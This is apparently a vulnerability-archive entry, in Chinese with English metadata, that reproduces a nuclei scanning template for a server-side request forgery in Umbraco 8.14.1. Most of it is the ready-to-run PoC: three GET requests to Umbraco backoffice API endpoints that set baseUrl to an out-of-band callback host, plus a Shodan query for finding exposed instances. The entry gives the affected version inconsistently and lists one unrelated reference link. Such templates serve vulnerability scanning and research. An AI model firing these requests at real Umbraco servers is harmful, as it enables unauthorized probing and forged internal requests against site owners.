---
title: 'umbraco-base-ssrf: Umbraco 8.14.1 - baseUrl Server-Side Request Forgery (SSRF)'
cve: ''
severity: 中危
type: ''
vendor: umbraco
product: Umbraco
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/umbraco-base-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/ULWgqCAzZ2Co4zLpxopwisAHxbhjxfJNlYx1KigL9EmZscjoBm-hKZSerhxHOScFYU1FcDpc6cV0gufL9xzAYjZ7HwNN9wuDVrfAe2B22Fa0Nqg_tIq7MZ8SLBSZ1ZY
references:
- https://nvd.nist.gov/vuln/detail/CVE-2021-47776
- https://www.exploit-db.com/exploits/50462
- https://github.com/advisories/GHSA-h66j-xm43-47pp
- https://cve.imfht.com/detail/CVE-2021-47776?lang=en
- https://www.cve.org/CVERecord?id=CVE-2021-47776
- https://www.sentinelone.com/vulnerability-database/cve-2021-47776/
- https://umbraco.com/blog/security-advisory-january-20-2022-medium-severity-security-vulnerability-identified-in-umbraco-cms/
- https://hossted.com/knowledge-base/newsflash/data-management-and-analytics/communication/istio-iptables-rule-injection-via-excludeinterfaces-annotation-2-2-2/
---

# umbraco-base-ssrf: Umbraco 8.14.1 - baseUrl Server-Side Request Forgery (SSRF)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ULWgqCAzZ2Co4zLpxopwisAHxbhjxfJNlYx1KigL9EmZscjoBm-hKZSerhxHOScFYU1FcDpc6cV0gufL9xzAYjZ7HwNN9wuDVrfAe2B22Fa0Nqg_tIq7MZ8SLBSZ1ZY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Umbraco
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Umbraco 8.1.4.1 allows attackers to use the baseUrl parameter to several programs to perform a server-side request forgery (SSRF) attack.

## PoC

```yaml
id: umbraco-base-ssrf

info:
  name: Umbraco 8.14.1 - baseUrl Server-Side Request Forgery (SSRF)
  author: dhiyaneshDk
  severity: medium
  description: Umbraco 8.1.4.1 allows attackers to use the baseUrl parameter to several programs to perform a server-side request forgery (SSRF) attack.
  reference:
    - https://www.exploit-db.com/exploits/50462
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 6.8
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 3
    shodan-query: http.html:"Umbraco"
  tags: oast,edb,ssrf,umbraco,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/umbraco/BackOffice/Api/Help/GetContextHelpForPage?section=content&tree=undefined&baseUrl=http://{{interactsh-url}}'
      - '{{BaseURL}}/umbraco/backoffice/UmbracoApi/Dashboard/GetRemoteDashboardContent?section=TryToAvoidGetCacheItem111&baseUrl=http://{{interactsh-url}}/'
      - '{{BaseURL}}/umbraco/backoffice/UmbracoApi/Dashboard/GetRemoteDashboardCss?section=AvoidGetCacheItem&baseUrl=http://{{interactsh-url}}/'

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"

      - type: dsl
        dsl:
          - "len(body_1)==0"
          - "len(body_2)==0"
          - "len(body_3)==0"
# digest: 4a0a0047304502203f97e7629d4511631f7cba1f2f6a25b1c1e582e4a4c0c5c972591c4d6d23ca6502210081acb850266756ace7c0ed91df357b835a902e2b19c419fa4904a4ca132bac7f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_umbraco-base-ssrf-umbraco-8-14-1-baseurl-server-side-request-forgery-ssrf.yaml`](../../pocs/2025/2025_umbraco-base-ssrf-umbraco-8-14-1-baseurl-server-side-request-forgery-ssrf.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/umbraco-base-ssrf.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2021-47776
- https://www.exploit-db.com/exploits/50462
- https://github.com/advisories/GHSA-h66j-xm43-47pp
- https://cve.imfht.com/detail/CVE-2021-47776?lang=en
- https://www.cve.org/CVERecord?id=CVE-2021-47776
- https://www.sentinelone.com/vulnerability-database/cve-2021-47776/
- https://umbraco.com/blog/security-advisory-january-20-2022-medium-severity-security-vulnerability-identified-in-umbraco-cms/
- https://hossted.com/knowledge-base/newsflash/data-management-and-analytics/communication/istio-iptables-rule-injection-via-excludeinterfaces-annotation-2-2-2/
